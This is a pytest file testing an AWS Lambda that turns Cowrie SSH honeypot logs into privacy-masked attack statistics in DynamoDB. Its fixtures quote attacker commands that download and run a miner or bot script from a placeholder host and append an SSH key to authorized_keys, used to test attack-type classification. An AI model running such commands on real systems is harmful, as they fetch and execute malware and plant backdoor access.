"""Tests for the Lambda in pipeline/handler.py, against fake S3 and DynamoDB (moto).

Nothing here talks to AWS: moto replaces both services in memory.
"""
import gzip
import json
import re
from collections import Counter
from pathlib import Path

import boto3
import pandas as pd
import pytest
from moto import mock_aws

import geo
import handler
from classify import classify_sessions
from load import load_events

BUCKET = "honeypot-logs-test"
TABLE = "honeypot-stats-test"
SAMPLE = Path(__file__).resolve().parent.parent / "data" / "sample"
FULL_IPV4 = re.compile(r"\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b")
COUNTRIES = {"185.220.101.7": "Germany", "45.9.1.2": "Russia"}


def fake_country(ip):
    return COUNTRIES.get(ip, "Unknown")


@pytest.fixture
def aws(monkeypatch):
    """Fake S3 bucket and DynamoDB table, with fake credentials."""
    for name, value in {"AWS_ACCESS_KEY_ID": "testing", "AWS_SECRET_ACCESS_KEY": "testing",
                        "AWS_SESSION_TOKEN": "testing", "AWS_DEFAULT_REGION": "eu-west-3"}.items():
        monkeypatch.setenv(name, value)
    with mock_aws():
        s3 = boto3.client("s3")
        s3.create_bucket(Bucket=BUCKET,
                         CreateBucketConfiguration={"LocationConstraint": "eu-west-3"})
        dynamodb = boto3.resource("dynamodb")
        table = dynamodb.create_table(
            TableName=TABLE,
            KeySchema=[{"AttributeName": "pk", "KeyType": "HASH"},
                       {"AttributeName": "sk", "KeyType": "RANGE"}],
            AttributeDefinitions=[{"AttributeName": "pk", "AttributeType": "S"},
                                  {"AttributeName": "sk", "AttributeType": "S"}],
            BillingMode="PAY_PER_REQUEST")
        yield s3, table


SETTINGS = {"country": fake_country, "exclude_ips": {"127.0.0.1", "203.0.113.7"},
            "salt": "test-salt", "now": 1_800_000_000}


def upload(s3, key, events, gz=False):
    body = "".join(json.dumps(e) + "\n" for e in events).encode()
    if gz:
        body = gzip.compress(body)
    s3.put_object(Bucket=BUCKET, Key=key, Body=body)


def run(s3, table, key, **overrides):
    return handler.process_object(s3, table, BUCKET, key, **{**SETTINGS, **overrides})


def n(table, pk, sk):
    """Value of one counter (0 if it doesn't exist)."""
    item = table.get_item(Key={"pk": pk, "sk": sk}).get("Item")
    return int(item["n"]) if item else 0


def everything(table):
    return table.scan()["Items"]


def connect(session, ip, ts="2026-11-24T11:00:00Z"):
    return {"eventid": "cowrie.session.connect", "session": session, "src_ip": ip,
            "timestamp": ts}


def command(session, ip, text, ts="2026-11-24T11:00:05Z"):
    return {"eventid": "cowrie.command.input", "session": session, "src_ip": ip,
            "input": text, "timestamp": ts}


def closed(session, ip, ts="2026-11-24T11:01:00Z"):
    return {"eventid": "cowrie.session.closed", "session": session, "src_ip": ip,
            "timestamp": ts}


# --- counters --------------------------------------------------------------------

def test_counts_one_chunk(aws):
    s3, table = aws
    upload(s3, "raw/a.json", [
        connect("s1", "185.220.101.7"),
        {"eventid": "cowrie.login.failed", "session": "s1", "src_ip": "185.220.101.7",
         "username": "root", "password": "123456", "timestamp": "2026-11-24T11:00:01Z"},
        connect("s2", "45.9.1.2", ts="2026-11-24T12:00:00Z"),
    ])
    assert run(s3, table, "raw/a.json") == 3

    for pk in ("DAY#2026-11-24", "TOTAL"):
        assert n(table, pk, "connections") == 2
        assert n(table, pk, "login_attempts") == 1
        assert n(table, pk, "password#123456") == 1
        assert n(table, pk, "country#Germany") == 1
        assert n(table, pk, "country#Russia") == 1
    assert n(table, "DAY#2026-11-24", "hour#11") == 1
    assert n(table, "DAY#2026-11-24", "hour#12") == 1


def test_chunks_add_up_per_day_and_in_total(aws):
    s3, table = aws
    upload(s3, "raw/a.json", [connect("s1", "185.220.101.7")])
    upload(s3, "raw/b.json", [connect("s2", "185.220.101.7", ts="2026-11-25T01:00:00Z")])
    run(s3, table, "raw/a.json")
    run(s3, table, "raw/b.json")

    assert n(table, "DAY#2026-11-24", "connections") == 1
    assert n(table, "DAY#2026-11-25", "connections") == 1
    assert n(table, "TOTAL", "connections") == 2


def test_my_own_ips_are_not_counted(aws):
    s3, table = aws
    upload(s3, "raw/a.json", [connect("me", "203.0.113.7"), connect("local", "127.0.0.1"),
                              connect("bot", "185.220.101.7")])
    assert run(s3, table, "raw/a.json") == 1
    assert n(table, "TOTAL", "connections") == 1
    assert n(table, "TOTAL", "unique_ips") == 1


def test_same_object_is_counted_once(aws):
    # S3 can deliver the same notification more than once
    s3, table = aws
    upload(s3, "raw/a.json", [connect("s1", "185.220.101.7")])
    assert run(s3, table, "raw/a.json") == 1
    assert run(s3, table, "raw/a.json") is None
    assert n(table, "TOTAL", "connections") == 1


def test_reads_gzipped_chunks(aws):
    s3, table = aws
    upload(s3, "raw/a.json.gz", [connect("s1", "185.220.101.7")], gz=True)
    run(s3, table, "raw/a.json.gz")
    assert n(table, "TOTAL", "connections") == 1


def test_broken_last_line_is_skipped(aws):
    s3, table = aws
    body = json.dumps(connect("s1", "185.220.101.7")) + '\n{"eventid": "cowrie.sess'
    s3.put_object(Bucket=BUCKET, Key="raw/a.json", Body=body.encode())
    assert run(s3, table, "raw/a.json") == 1


def test_failed_write_can_be_retried(aws, monkeypatch):
    s3, table = aws
    upload(s3, "raw/a.json", [connect("s1", "185.220.101.7")])

    def broken(*args, **kwargs):
        raise RuntimeError("DynamoDB throttled")
    monkeypatch.setattr(handler, "add_counts", broken)
    with pytest.raises(RuntimeError):
        run(s3, table, "raw/a.json")

    monkeypatch.undo()
    assert run(s3, table, "raw/a.json") == 1  # not wrongly marked as done
    assert n(table, "TOTAL", "connections") == 1


def test_very_long_keys_are_cut(aws):
    s3, table = aws
    upload(s3, "raw/a.json", [{"eventid": "cowrie.login.failed", "username": "root",
                               "password": "p" * 5000, "timestamp": "2026-11-24T11:00:00Z"}])
    run(s3, table, "raw/a.json")
    assert n(table, "TOTAL", "password#" + "p" * handler.KEY_MAX) == 1


# --- unique IPs ------------------------------------------------------------------

def test_unique_ips_per_day_and_all_time(aws):
    s3, table = aws
    upload(s3, "raw/a.json", [connect("s1", "185.220.101.7"), connect("s2", "185.220.101.7"),
                              connect("s3", "45.9.1.2")])
    upload(s3, "raw/b.json", [connect("s4", "185.220.101.7", ts="2026-11-25T01:00:00Z")])
    run(s3, table, "raw/a.json")
    run(s3, table, "raw/b.json")

    assert n(table, "DAY#2026-11-24", "unique_ips") == 2
    assert n(table, "DAY#2026-11-25", "unique_ips") == 1   # seen again on a new day
    assert n(table, "TOTAL", "unique_ips") == 2           # but still 2 IPs in total


def test_salt_changes_the_hash():
    assert handler.hash_ip("1.2.3.4", "a") != handler.hash_ip("1.2.3.4", "b")


# --- sessions --------------------------------------------------------------------

def test_session_spread_over_two_chunks_is_classified_when_it_closes(aws):
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [connect("s1", ip), command("s1", ip, "uname -a")])
    upload(s3, "raw/b.json", [command("s1", ip, "curl -o /tmp/xmrig http://x"),
                              closed("s1", ip)])
    run(s3, table, "raw/a.json")
    assert n(table, "TOTAL", "command_sessions") == 0   # still open

    run(s3, table, "raw/b.json")
    assert n(table, "TOTAL", "command_sessions") == 1
    assert n(table, "TOTAL", "attack_type#crypto-miner") == 1
    assert n(table, "TOTAL", "download_sessions") == 1


def test_chunks_processed_in_the_wrong_order(aws):
    # without reserved concurrency, the chunk with "closed" can be done first
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [connect("s1", ip), command("s1", ip, "uname -a")])
    upload(s3, "raw/b.json", [command("s1", ip, "wget http://x/bot.sh"), closed("s1", ip)])
    run(s3, table, "raw/b.json")
    run(s3, table, "raw/a.json")

    assert n(table, "TOTAL", "command_sessions") == 1
    assert n(table, "TOTAL", "attack_type#malware download") == 1
    assert n(table, "TOTAL", "download_sessions") == 1


def test_late_commands_correct_the_label(aws):
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [command("s1", ip, "uname -a"), closed("s1", ip)])
    upload(s3, "raw/b.json", [command("s1", ip, "./xmrig")])  # arrives late
    run(s3, table, "raw/a.json")
    assert n(table, "TOTAL", "attack_type#reconnaissance") == 1

    run(s3, table, "raw/b.json")
    assert n(table, "TOTAL", "attack_type#reconnaissance") == 0
    assert n(table, "TOTAL", "attack_type#crypto-miner") == 1
    assert n(table, "DAY#2026-11-24", "attack_type#crypto-miner") == 1
    assert n(table, "TOTAL", "command_sessions") == 1  # still one session


def test_label_session_with_stale_copy_does_not_double_count(aws):
    # two Lambdas at once: one labels the session, the other still holds
    # an older copy of it and tries to label it too
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [command("s1", ip, "uname -a"), closed("s1", ip)])
    key = {"pk": "SESSION#s1", "sk": "STATE"}

    run(s3, table, "raw/a.json")
    stale = {**table.get_item(Key=key)["Item"]}
    del stale["counted_label"], stale["counted_download"]  # as seen before labelling

    assert handler.label_session(table, stale) == Counter()
    assert n(table, "TOTAL", "command_sessions") == 1


def test_label_session_with_stale_commands_uses_the_full_list(aws):
    # another Lambda appended "./xmrig" but hasn't labelled the session yet,
    # while this one still holds a copy with only the first command
    _, table = aws
    key = {"pk": "SESSION#s1", "sk": "STATE"}
    table.put_item(Item={**key, "commands": ["uname -a", "./xmrig"],
                         "closed_day": "2026-11-24"})
    stale = {**key, "commands": ["uname -a"], "closed_day": "2026-11-24"}

    changes = handler.label_session(table, stale)
    # labelled from the full list, not the stale copy
    assert changes == Counter({("2026-11-24", "command_sessions", ""): 1,
                               ("2026-11-24", "attack_type", "crypto-miner"): 1})
    assert table.get_item(Key=key)["Item"]["counted_label"] == "crypto-miner"


def test_same_label_twice_changes_nothing(aws):
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [command("s1", ip, "uname -a"), closed("s1", ip)])
    upload(s3, "raw/b.json", [command("s1", ip, "whoami")])  # still recon
    run(s3, table, "raw/a.json")
    run(s3, table, "raw/b.json")
    assert n(table, "TOTAL", "attack_type#reconnaissance") == 1
    assert n(table, "TOTAL", "command_sessions") == 1


def test_session_without_commands_is_not_classified(aws):
    s3, table = aws
    upload(s3, "raw/a.json", [connect("s1", "185.220.101.7"), closed("s1", "185.220.101.7")])
    run(s3, table, "raw/a.json")
    assert n(table, "TOTAL", "command_sessions") == 0


def test_open_sessions_expire(aws):
    s3, table = aws
    upload(s3, "raw/a.json", [command("s1", "185.220.101.7", "ls")])
    run(s3, table, "raw/a.json")
    item = table.get_item(Key={"pk": "SESSION#s1", "sk": "STATE"})["Item"]
    assert int(item["expires"]) == SETTINGS["now"] + handler.SESSION_TTL


# --- privacy ---------------------------------------------------------------------

def test_no_raw_ip_is_ever_stored(aws):
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [
        connect("s1", ip),
        {"eventid": "cowrie.login.success", "session": "s1", "src_ip": ip,
         "username": "root", "password": "10.0.0.1", "timestamp": "2026-11-24T11:00:01Z"},
        command("s1", ip, "nohup ./sshd 45.9.1.2 45.9.1.3 &"),
        {"eventid": "cowrie.session.file_download", "session": "s1", "src_ip": ip,
         "url": "http://45.9.1.2/bot.sh", "timestamp": "2026-11-24T11:00:06Z"},
    ])
    run(s3, table, "raw/a.json")

    stored = json.dumps(everything(table), default=str)
    assert not FULL_IPV4.findall(stored)
    # the masked command is still there for the dashboard
    assert n(table, "TOTAL", "command#nohup ./sshd 45.9.x.x 45.9.x.x &") == 1


# --- same results as the offline scripts ----------------------------------------

def test_sample_gives_the_same_numbers_as_the_offline_scripts(aws):
    s3, table = aws
    sample = SAMPLE / "cowrie.json"
    s3.put_object(Bucket=BUCKET, Key="raw/sample.json", Body=sample.read_bytes())
    run(s3, table, "raw/sample.json", exclude_ips=set())

    df = load_events(SAMPLE, exclude_mine=False)
    conns = df[df.eventid == "cowrie.session.connect"]
    logins = df[df.eventid.isin(["cowrie.login.failed", "cowrie.login.success"])]
    assert len(conns) > 0
    assert n(table, "TOTAL", "connections") == len(conns)
    assert n(table, "TOTAL", "unique_ips") == conns.src_ip.nunique()
    assert n(table, "TOTAL", "login_attempts") == len(logins)
    assert n(table, "TOTAL", "commands") == (df.eventid == "cowrie.command.input").sum()


def attack_sessions():
    """One closed session per attack type, plus one that only scans."""
    sessions = {
        "miner": ["curl -o /tmp/xmrig http://x", "/tmp/xmrig"],
        "backdoor": ["echo ssh-rsa AAAA >> ~/.ssh/authorized_keys"],
        "dropper": ["wget http://x/bot.sh", "sh bot.sh"],
        "recon": ["uname -a", "cat /proc/cpuinfo"],
        "idle": ["ls", "exit"],
    }
    events = []
    for i, (session, cmds) in enumerate(sessions.items()):
        ip = f"185.220.101.{i}"
        events.append(connect(session, ip))
        events += [command(session, ip, c) for c in cmds]
        events.append(closed(session, ip))
    events += [connect("scan", "45.9.1.2"), closed("scan", "45.9.1.2")]
    return events


def test_attack_types_match_classify_py(aws):
    s3, table = aws
    events = attack_sessions()
    # cut into 3 chunks, so sessions are spread over several objects
    third = len(events) // 3
    for i, chunk in enumerate([events[:third], events[third:2 * third], events[2 * third:]]):
        upload(s3, f"raw/{i}.json", chunk)
        run(s3, table, f"raw/{i}.json")

    sessions = classify_sessions(pd.DataFrame(events))  # how classify.py sees them
    got = {item["sk"].split("#", 1)[1]: int(item["n"]) for item in everything(table)
           if item["pk"] == "TOTAL" and item["sk"].startswith("attack_type#")}
    assert got == dict(Counter(sessions.attack_type))
    assert len(got) == 5  # every label showed up
    assert n(table, "TOTAL", "command_sessions") == len(sessions)
    assert n(table, "TOTAL", "download_sessions") == sessions.downloaded.sum()


# --- Lambda entry point ----------------------------------------------------------

def s3_event(*keys):
    return {"Records": [{"s3": {"bucket": {"name": BUCKET}, "object": {"key": k}}}
                        for k in keys]}


@pytest.fixture
def lambda_env(monkeypatch):
    monkeypatch.setenv("TABLE_NAME", TABLE)
    monkeypatch.setenv("IP_HASH_SALT", "test-salt")
    monkeypatch.setenv("MY_IPS", "203.0.113.7")
    # no real country database in tests
    monkeypatch.setattr(handler, "_geo_ready", True)
    monkeypatch.setattr(geo, "country", fake_country)


def test_lambda_handler_end_to_end(aws, lambda_env):
    s3, table = aws
    upload(s3, "raw/2026-11-24/chunk 1.json", [connect("s1", "185.220.101.7"),
                                               connect("me", "203.0.113.7")])
    # S3 URL-encodes keys in notifications (space -> +)
    event = s3_event("raw/2026-11-24/chunk+1.json")

    assert handler.lambda_handler(event, None) == {"objects": 1, "already_done": 0, "events": 1}
    assert handler.lambda_handler(event, None) == {"objects": 0, "already_done": 1, "events": 0}
    assert n(table, "TOTAL", "connections") == 1
    assert n(table, "TOTAL", "country#Germany") == 1


def test_lambda_refuses_to_run_without_salt(aws, lambda_env, monkeypatch):
    monkeypatch.delenv("IP_HASH_SALT")
    with pytest.raises(RuntimeError, match="IP_HASH_SALT"):
        handler.lambda_handler(s3_event("raw/a.json"), None)


def test_lambda_opens_the_country_database_from_geoip_db(monkeypatch):
    opened = []
    monkeypatch.setattr(handler, "_geo_ready", False)
    monkeypatch.setattr(geo, "open_reader", opened.append)
    monkeypatch.setenv("IP_HASH_SALT", "x")
    monkeypatch.setenv("GEOIP_DB", "/opt/geo/dbip-country-lite.mmdb")
    handler.settings_from_env()
    handler.settings_from_env()
    assert opened == ["/opt/geo/dbip-country-lite.mmdb"]  # once per container


# --- latest activity list ---------------------------------------------------------

def recent_items(table):
    return [i for i in everything(table) if i["pk"] == "RECENT"]


def login(session, ip, user="root", ok=True, ts="2026-11-24T11:00:02Z"):
    return {"eventid": "cowrie.login.success" if ok else "cowrie.login.failed",
            "session": session, "src_ip": ip, "username": user, "password": "secret",
            "timestamp": ts}


def test_finished_sessions_that_did_something_are_listed(aws):
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [
        connect("s1", ip), login("s1", ip), command("s1", ip, "uname -a"), closed("s1", ip),
        connect("scan", "45.9.1.2"), closed("scan", "45.9.1.2"),       # port scan: not listed
        connect("open", ip), command("open", ip, "ls"),                 # not finished yet
    ])
    run(s3, table, "raw/a.json")

    items = recent_items(table)
    assert len(items) == 1
    item = items[0]
    assert item["sk"] == "2026-11-24T11:01:00Z#s1"
    assert item["country"] == "Germany"
    assert item["usernames"] == ["root"] and item["login_ok"] is True
    assert item["commands"] == ["uname -a"] and item["attack_type"] == "reconnaissance"
    assert "password" not in item
    assert int(item["expires"]) == SETTINGS["now"] + handler.RECENT_TTL


def test_late_chunk_updates_the_listed_session(aws):
    # the "closed" chunk is processed first, the chunk with commands after it
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [connect("s1", ip), command("s1", ip, "uname -a")])
    upload(s3, "raw/b.json", [command("s1", ip, "./xmrig"), closed("s1", ip)])
    run(s3, table, "raw/b.json")
    run(s3, table, "raw/a.json")

    items = recent_items(table)
    assert len(items) == 1                       # rewritten, not duplicated
    assert sorted(items[0]["commands"]) == ["./xmrig", "uname -a"]
    assert items[0]["attack_type"] == "crypto-miner"
    assert items[0]["time"] == "2026-11-24T11:00:00Z"  # start time arrived late too
    assert items[0]["country"] == "Germany"


def test_older_copy_never_replaces_the_listed_session(aws):
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [command("s1", ip, "uname -a"), closed("s1", ip)])
    upload(s3, "raw/b.json", [command("s1", ip, "./xmrig")])
    run(s3, table, "raw/a.json")
    old = {**table.get_item(Key={"pk": "SESSION#s1", "sk": "STATE"})["Item"]}
    run(s3, table, "raw/b.json")

    handler.save_recent(table, "s1", old, SETTINGS["now"])  # a slow Lambda, older copy
    assert recent_items(table)[0]["commands"] == ["uname -a", "./xmrig"]


def test_recent_list_never_stores_an_ip(aws):
    s3, table = aws
    ip = "185.220.101.7"
    upload(s3, "raw/a.json", [
        connect("s1", ip), login("s1", ip, user="10.0.0.1"),
        command("s1", ip, "nohup ./sshd 45.9.1.2 45.9.1.3 &"),
        {"eventid": "cowrie.session.file_upload", "session": "s1", "src_ip": ip,
         "filename": "45.9.1.2.sh", "timestamp": "2026-11-24T11:00:06Z"},
        closed("s1", ip),
    ])
    run(s3, table, "raw/a.json")
    stored = json.dumps(recent_items(table), default=str)
    assert recent_items(table) and not FULL_IPV4.findall(stored)
